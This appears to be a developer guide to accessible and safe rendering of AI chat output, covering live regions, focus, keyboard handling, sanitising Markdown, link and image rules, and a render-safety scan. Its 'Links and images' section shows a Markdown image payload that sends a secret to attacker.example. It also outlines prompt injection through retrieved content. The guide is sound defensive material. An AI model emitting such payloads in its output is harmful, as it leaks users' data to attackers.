# Accessibility and safe rendering

Read this when wiring live regions, focus, keyboard shortcuts and reduced motion, or when choosing how Markdown, links, images and generated UI are rendered.

## Contents

- Announce states, not tokens
- Focus
- Keyboard
- Motion and colour
- Treat model output as untrusted
- Links and images
- Generated UI and code
- Running the scan

## Announce states, not tokens

- Keep the streamed message out of any live region. Put a separate, visually hidden status element with `role="status"` (polite) in the page from the start, and write short state changes into it: "Assistant is replying", "Searching help articles", "Reply complete". Reason: a live region on the message reads every token, and a region added at the same moment as its text is often not announced at all.
- Announce once at the start and once at the end of a reply. For long replies, an optional "Reply complete, 6 paragraphs" helps people decide whether to read now.
- Use an assertive announcement (or `role="alert"`) only when the user must act or something failed: an approval request, an error, going offline. Reason: assertive interrupts whatever the user is reading.
- Mark the message container `aria-busy="true"` while it streams and `false` when it ends, so assistive technology can treat it as one update.
- Give each message an accessible author label ("You", "Assistant") and keep reading order equal to visual order.

## Focus

- After sending, keep focus in the composer. Reason: the user may want to type the next message or press Escape to stop.
- When an approval card appears, do not move focus to it unless the user is idle in the composer; announce it instead, and make it reachable with one shortcut. Reason: stealing focus mid-typing sends keystrokes to the wrong control.
- After Approve or Deny, move focus to the next sensible place: the card's resulting status or back to the composer.
- After closing a dialog (share, feedback), return focus to the control that opened it.
- Never move focus because a token, card or citation arrived.

## Keyboard

- Enter sends and Shift+Enter adds a line, except during text composition for languages that use an input method editor, where Enter confirms the composition. Reason: sending half-composed Japanese or Chinese text is a known failure.
- Escape stops an active run when focus is in the chat; a second Escape does nothing harmful.
- Up arrow in an empty composer edits the last user message, if the product supports edits.
- Every message action, branch switcher, citation and tool card is reachable by Tab, with a visible focus ring.
- List shortcuts in a help panel, and do not override the browser's or the screen reader's own keys.

## Motion and colour

- Respect `prefers-reduced-motion`: no blinking caret, shimmer, typewriter effect or bouncing dots; static text names the state instead.
- State never relies on colour alone: errors carry a word and an icon, approvals a heading. Check contrast for every state colour in light and dark themes.
- Stop flashing and looping animation after a few seconds or when the tab is hidden.

## Treat model output as untrusted

Model text can contain anything a retrieved page, a document or a tool result put into its context, including instructions written by an attacker.

- Render Markdown to elements with a renderer that escapes HTML by default, and keep raw HTML off. If HTML is unavoidable, pass it through a maintained sanitiser (for example `DOMPurify`, or your framework's built-in sanitising) with a small allow-list. Reason: raw HTML from a model is a cross-site scripting hole.
- Never pass model output to `dangerouslySetInnerHTML`, `v-html`, `{@html}`, `innerHTML`, `srcdoc` or `eval`. The scan below finds these.
- Do not let model text call tools by itself. A tool call comes through the structured tool channel and the approval rules, never from parsing a link or a phrase in the reply.

## Links and images

- Show where a link goes: the full domain on hover or focus, and a mark on links that leave the product. Open external links in a new tab with `rel="noopener noreferrer"`.
- Never follow a link automatically, prefetch it, or open it in response to model output. Reason: an injected link can carry the user's data in its query string.
- Block or proxy remote images in model output, or allow only known hosts. Reason: a Markdown image URL is fetched as soon as it renders, so `![x](https://attacker.example/?q=<secret>)` sends data without a click.
- Allow only safe link schemes (`https`, `mailto`, and your own app routes). Drop `javascript:` and `data:` links.

## Generated UI and code

- When the model asks for a chart, form or card, map its structured output to a component you already ship, after validating it against that component's schema. Unknown component types render as a plain-text fallback. Reason: rendering model-written components or code executes whatever was injected.
- Keep a "Show source data" toggle next to any generated view, so a misrendered layout never hides the facts.
- Render code blocks as inert text with a Copy button. Running code goes through a separate, sandboxed tool with its own approval.

## Running the scan

```bash
python3 <skill-folder>/scripts/render_safety_scan.py <src-folder> [--exclude "**/*.test.tsx"] [--strict] [--json]
```

Read each `high` finding and decide: replace the sink with element rendering, add a sanitiser, or, if the input is fully under your control (a static template from your own bundle), mark the line `render-safety: ignore <reason>`. A `review` finding has a sanitiser nearby; confirm the sanitiser covers the value that reaches the sink. The scan is a first pass: it cannot see data flow, so also check where model text is passed into components under other names.
